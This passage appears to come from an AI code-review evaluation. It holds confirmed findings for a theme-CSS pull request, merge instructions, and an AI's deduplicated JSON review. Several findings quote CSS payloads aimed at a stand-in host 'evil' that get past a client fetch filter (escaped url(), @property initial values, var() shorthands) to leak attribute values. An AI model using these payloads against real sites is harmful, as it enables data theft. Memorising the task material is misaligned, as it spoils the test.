Trigger: import a theme file that has `css` and an id that already exists, then choose 'copy'. resolveConflicts calls `installCustomTheme(versionedCopy(theme, preferredName))`, and versionedCopy rebuilds the theme via `parseThemeFile({ version, name, appearance: theme.appearance, colors: theme.colors, ...(theme.variants ? {...} : {}), ...(theme.managed ? { managed: true } : {}) })` (lines 334-341 and 345-352) without `css`. The installed copy has no custom CSS even though this PR makes css part of the theme file and says it is included in exports.

[11] apps/web/src/vscodeThemeImport.ts:444 Batch import renaming/pairing rebuilds themes without css
Trigger: drop several T3 theme files with css at once. installThemeBatch runs `pairVsCodeThemes(resolveThemeLabelCollisions(parsed))`. When two files share an id, resolveThemeLabelCollisions' `rename` calls `parseThemeFile({ version, name, appearance, colors, variants?, managed? })` with no css. When labels like 'X Light'/'X Dark' pair, pairVsCodeThemes calls `parseThemeFile({ ..., name: key, appearance: 'light', colors: group.light[0]!.colors, variants: { dark: group.dark[0]!.colors } })` with no css. The installed themes lose their custom CSS.

[12] packages/shared/src/themeCss.ts:6 Escaped url() inside if() or a custom --function() bypasses the client fetch filter
Trigger: theme CSS `[data-x] { background-image: if(style(--a: 1): u\72l(https://evil/a); else: none) }` (or `--f(u\72l(...))` with an @function). Values with arbitrary substitution functions stay unparsed, so getPropertyValue returns the raw text with the escape. themeCssValueFetches only rejects escapes when `property.startsWith("--") || UNPARSED_VALUE.test(value)` with `const UNPARSED_VALUE = /var\(|env\(|attr\(/i;`. `if(` and `--f(` are not listed, and `u\72l(` does not match URL_NOT_LOCAL or FETCHES_BY_STRING, so stripFetches keeps the declaration. At compute time the escape tokenizes to url() and the browser fetches the remote URL. The desktop app pins Electron 44 (Chromium with if() and @function). The server check is text-only and documented as bypassable by escapes, so this client check is the only guard.

# Task

Produce the review with exactly one finding per distinct defect. A defect is one root cause: one code change fixes it. The author reads every finding, so the same root cause must not appear twice.

- Findings with the same root cause become one finding, even when they describe different triggers, symptoms, files or lines. Read the code to decide: when one change fixes both, merge them. Keep the location where the fix belongs, and list each symptom and the other locations in the body.
- A finding that describes several defects with different fixes becomes one finding per defect.
- Keep every defect. Do not drop a finding because it looks minor or because you doubt it; the verifiers already decided that. Do not add defects that are not in the list.

# Rules

1. The evaluation is frozen at 2026-11-12T04:44:52-08:00. Do not read the review comments, discussion or later commits of pull request #35247. Do not use content created after 2026-11-12T04:44:52-08:00.
2. Your full trace is published.

# Output

End your answer with one JSON code block, and nothing after it. List in `sources` the indexes of the confirmed findings each one comes from; every index appears at least once:

```json
{"findings": [{"file": "path", "line": 123, "title": "one line", "body": "the trigger, the wrong result, and the quoted line", "sources": [0, 3]}]}
```

````

## Turn 1

Thinking:

```
I'm working out which of the items should be merged. Items [1] and [2] share a root cause in the staging path, so they go together. Item [3] also involves the staging path, but its fix may differ, so I'm checking whether one change, like an exclusive create with a random name, could cover all three.

I'm weighing whether a single change could cover [3] as well as [1] and [2], since a random staging name would make the path unpredictable and so would also close off the symlink route. Still, they read as separate defects: a race in one case, a missing exclusive open in the other. So I'll leave them apart, though reusing the CLI's publisher might fix both.

Items [5] and [6] share the same failure, where a failed replacement deletes the previous theme, so they get merged. Item [4] is a different problem, where the publish passes while later themes push past the total limit, and its fix is to verify that every previously served theme still remains.

Separating [9], [10], and [11] from the others, since each needs a different fix in a different place. I'll quickly confirm the line numbers before writing up the results.


```

I merged the 13 confirmed findings into 10 defects, one per root cause. I only regrouped what the verifiers confirmed; I didn't re-run any triggers.

**Merged:**
- **[1] and [2]:** Both come from the staging name `${destination}.staging-${process.pid}`, which is the same for every publish of one id. A per-call unique staging name fixes both.
- **[5] and [6]:** Both are the failure path deleting `destination`, which by then holds the replacement, so the old theme is lost. Keeping a backup of the old file and restoring it fixes both.
- **[7] and [8]:** Both are `@property` rules being skipped by `stripFetches`, so `initialValue` is never checked.

**Kept separate, though they look close:**
- **[3] vs [1]/[2]:** The symlink issue comes from writing without an exclusive create. A unique staging name alone fixes the race but not that.
- **[4] vs [5]/[6]:** The first is a success that drops *other* themes past the size limit. The second is a failure that deletes the theme being replaced. They need different fixes.
- **[9] vs [12]:** [9] is about shorthands whose longhands report an empty value. [12] is a regex that misses `if(` and `--f(`. Each needs its own change.
- **[10] vs [11]:** Different files and different rebuild functions, each dropping `css` on its own.

```json
{"findings": [
{"file": "apps/server/src/environmentTheme.ts", "line": 249, "title": "Publish accepts color-only themes the web client drops, so t3_theme_set reports success but no client switches", "body": "publish validates only with environmentThemeFileHasColors, which is `(file.colors !== undefined && Object.keys(file.colors).length > 0)`. The contract allows any key matching /^[a-zA-Z][a-zA-Z0-9]{0,63}$/ with any non-empty string. So t3_theme_set({themeId: \"x\", theme: {name, appearance: \"dark\", colors: {typo: \"red\"}}}) writes the file, returns {published: true} and sets defaultTheme \"x\". The web client's publishedThemeDefinitions keeps a theme only if it has canvas+accent or a known role with a valid color (lenientThemeColorOverrides), so it drops this theme. getThemeDefinition(\"x\") is null and adoptDefaultTheme returns at `if (generation === null || definition === null) return;`. No client switches, but the agent was told the call succeeded.", "sources": [0]},
{"file": "apps/server/src/environmentTheme.ts", "line": 260, "title": "Concurrent publishes of the same theme id share one staging file", "body": "`const staging = `${destination}.staging-${process.pid}`;` is the same for every publish of a given themeId in the process. The makeDirectory/write/rename/cleanup chain is not under refreshSemaphore or any lock. With two concurrent t3_theme_set calls for the same id: A writes staging, B truncates and rewrites it, then A renames B's content into place and reports success. B's rename then fails with ENOENT, `Effect.tapError(() => fs.remove(staging, ...))` runs, and B reports not-published even though its content is the one served. Overlapping truncating writes can also leave mixed content that the reader rejects, and the post-check then removes the destination. Use a unique staging name per call.", "sources": [1, 2]},
{"file": "apps/server/src/environmentTheme.ts", "line": 262, "title": "MCP publish writes through a symlink at the predictable staging path", "body": "`Effect.andThen(fs.writeFileString(staging, contents))` opens `${destination}.staging-${process.pid}` with a normal open, which follows a symlink already at that path, so the theme JSON overwrites the symlink's target. The CLI publisher in cli/theme.ts:319-330 unlinks the path and opens it with `O_CREAT | O_EXCL` (\"O_EXCL prevents following a symlink at the predictable staging path\"), and cli/theme.test.ts asserts it \"never writes through a symlink at the staging path\". The new MCP publish path does not have that guard.", "sources": [3]},
{"file": "apps/server/src/environmentTheme.ts", "line": 269, "title": "Publish succeeds while pushing later themes past the total-size limit", "body": "readPublishedThemes walks entries in sorted order and `break`s once `totalBytes > MAX_THEME_TOTAL_BYTES` (192 KiB). Publishing a new or larger theme whose id sorts before existing themes can push the running total over the limit, so later themes are no longer served. The post-write check `if (!themes.some((theme) => theme.id === themeId))` only confirms the new id. The call returns success while previously published themes disappear from clients.", "sources": [4]},
{"file": "apps/server/src/environmentTheme.ts", "line": 270, "title": "A failed replacement deletes the previously published theme", "body": "Trigger: published themes total close to MAX_THEME_TOTAL_BYTES, and t3_theme_set republishes an existing themeId with a larger file that is still valid (under 32 KiB). `Effect.andThen(fs.rename(staging, destination))` overwrites the old file first. readPublishedThemes then stops at `if (totalBytes > MAX_THEME_TOTAL_BYTES) ... break;` before reaching this id, so refresh does not return it. The failure path runs `yield* fs.remove(destination, { force: true }).pipe(Effect.ignore);`, and destination now holds the replacement. The original theme is deleted for good and the call only reports \"not-published\". Nothing keeps a backup of the old contents (the CLI keeps a `.rollback-` copy). The old theme should stay unchanged.", "sources": [5, 6]},
{"file": "apps/web/src/themeCss.ts", "line": 13, "title": "@property initial-value url() bypasses the client no-remote-load filter", "body": "Trigger: theme CSS such as `@property --leak { syntax: \"*\"; inherits: true; initial-value: url(https://evil/x); } input[value^=a] { background-image: var(--leak); }`. stripFetches only looks at rules matching `if (\"style\" in rule && rule.style instanceof CSSStyleDeclaration)` or `if (\"cssRules\" in rule && rule.cssRules instanceof CSSRuleList)`. A CSSPropertyRule has neither, because its value is in `initialValue`, so the URL is never removed. The consuming `background-image: var(--leak)` passes themeCssValueFetches because it has no url( and no backslash. The browser substitutes the registered initial value and fetches the remote URL. Imported and saved themes get no server check (parseThemeFile only checks length). Agent publishes can get past the server text check with an escaped `u\\72l(`. This breaks the stated guarantee that theme CSS cannot load files. Fix: drop CSSPropertyRule, or check `initialValue` with themeCssValueFetches.", "sources": [7, 8]},
{"file": "apps/web/src/themeCss.ts", "line": 17, "title": "Shorthand that mixes var() and a remote url() passes the filter", "body": "Trigger: `input[value^=a] { background: var(--x, ) url(https://evil/a.png); }`. A shorthand containing var() is stored as longhands whose values are pending substitution. The loop over `const property = style.item(index);` lists only the longhands, and getPropertyValue returns '' for each, so `themeCssValueFetches(property, style.getPropertyValue(property))` returns false and nothing is removed. At computed-style time the var() is substituted and the remote url() loads, which can leak on-screen attribute values to another host. The same applies to list-style, mask, border-image and -webkit-mask. Imported, saved and environment-file themes get no server text check.", "sources": [9]},
{"file": "packages/shared/src/themeCss.ts", "line": 6, "title": "Escaped url() inside if() or a custom --function() bypasses the client fetch filter", "body": "Trigger: `[data-x] { background-image: if(style(--a: 1): u\\72l(https://evil/a); else: none) }`, or `--f(u\\72l(...))` with an @function. Values that use arbitrary substitution functions stay unparsed, so getPropertyValue returns the raw text with the escape still in it. themeCssValueFetches only rejects escapes when `property.startsWith(\"--\") || UNPARSED_VALUE.test(value)`, and `const UNPARSED_VALUE = /var\\(|env\\(|attr\\(/i;` does not include `if(` or `--f(`. `u\\72l(` matches neither URL_NOT_LOCAL nor FETCHES_BY_STRING, so stripFetches keeps the declaration. At compute time the escape tokenizes to url() and the browser fetches the URL. The desktop app pins Electron 44, whose Chromium supports if() and @function. The server check is text-only and documented as bypassable, so this client check is the only guard.", "sources": [12]},
{"file": "apps/web/src/components/settings/ThemeImportDialog.tsx", "line": 334, "title": "Importing a conflicting theme as a copy silently drops its custom CSS", "body": "Trigger: import a theme file that has `css` and an id that already exists, then choose 'copy'. resolveConflicts calls `installCustomTheme(versionedCopy(theme, preferredName))`. versionedCopy rebuilds the theme with `parseThemeFile({ version, name, appearance: theme.appearance, colors: theme.colors, ...(theme.variants ? {...} : {}), ...(theme.managed ? { managed: true } : {}) })` (lines 334-341 and 345-352) and leaves out `css`. The installed copy has no custom CSS, even though this PR makes css part of the theme file and says it is included in exports.", "sources": [10]},
{"file": "apps/web/src/vscodeThemeImport.ts", "line": 444, "title": "Batch import renaming/pairing rebuilds themes without css", "body": "Trigger: drop several T3 theme files with css at once. installThemeBatch runs `pairVsCodeThemes(resolveThemeLabelCollisions(parsed))`. When two files share an id, resolveThemeLabelCollisions' `rename` calls `parseThemeFile({ version, name, appearance, colors, variants?, managed? })` without css. When labels such as 'X Light'/'X Dark' pair, pairVsCodeThemes calls `parseThemeFile({ ..., name: key, appearance: 'light', colors: group.light[0]!.colors, variants: { dark: group.dark[0]!.colors } })` without css. The installed themes lose their custom CSS.", "sources": [11]}
]}
```
